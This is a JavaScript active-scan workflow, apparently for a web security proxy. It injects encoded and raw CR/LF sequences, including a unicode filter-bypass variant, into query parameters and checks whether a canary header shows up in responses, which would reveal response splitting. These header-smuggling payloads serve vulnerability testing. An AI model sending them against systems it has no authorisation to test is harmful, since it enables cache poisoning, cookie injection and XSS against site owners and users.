/**
 * ============================================================================
 *  ACTIVE WORKFLOW — CRLF Injection / Response Splitting Prober
 * ============================================================================
 *  WHAT IT DOES
 *    Injects encoded CR/LF sequences carrying a custom header + canary into
 *    params, then checks whether the server reflects our header into the
 *    RESPONSE headers (response splitting / header injection -> cache poisoning,
 *    XSS via Set-Cookie, etc.).
 *
 *  HOW TO RUN  (ACTIVE — right-click a request)
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("no request"); return; }
  const rid = Math.random().toString(36).slice(2, 8);
  const hdrName = "x-crlf-" + rid;
  const payloads = [
    `%0d%0a${hdrName}:${rid}`,
    `%0a${hdrName}:${rid}`,
    `%E5%98%8A%E5%98%8D${hdrName}:${rid}`, // unicode CRLF bypass
    `\r\n${hdrName}:${rid}`,
  ];
  const params = (request.getQuery() || "").split("&").filter(Boolean).map((p) => p.split("=")[0]);
  const targets = params.length ? params : [null];
  let hit = false;
  for (const name of targets) for (const pl of payloads) {
    const spec = request.toSpec();
    if (name) {
      const parts = (request.getQuery() || "").split("&").filter(Boolean).filter((p) => p.split("=")[0] !== name);
      parts.push(name + "=" + pl); // deliberately NOT re-encoding so raw CRLF reaches server
      try { spec.setQuery(parts.join("&")); } catch (e) { continue; }
    } else {
      try { spec.setPath(request.getPath() + "?q=" + pl); } catch (e) { continue; }
    }
    let res; try { res = await sdk.requests.send(spec); } catch (e) { continue; }
    let reflected = false;
    try { const h = res.response.getHeaders() || {}; for (const k in h) if (k.toLowerCase() === hdrName) reflected = true; } catch (e) {}
    if (reflected) {
      hit = true;
      sdk.console.log(`[CRLF] "${name || "path"}" injected response header via: ${pl}`);
      await sdk.findings.create({ title: `CRLF / response-header injection — "${name || "path"}"`, description: `Injecting CRLF via "${name || "path"}" (${pl}) on ${request.getPath()} (${request.getHost()}) caused our header "${hdrName}" to appear in the RESPONSE. This enables response splitting, cache poisoning, cookie injection, and header-based XSS. Fix: strip CR/LF from values used in headers. See payloads/headers/.`, reporter: "Active: CRLF Injection", request: res.request });
      break;
    }
  }
  if (!hit) sdk.console.log("CRLF: injected header not reflected in response headers.");
}
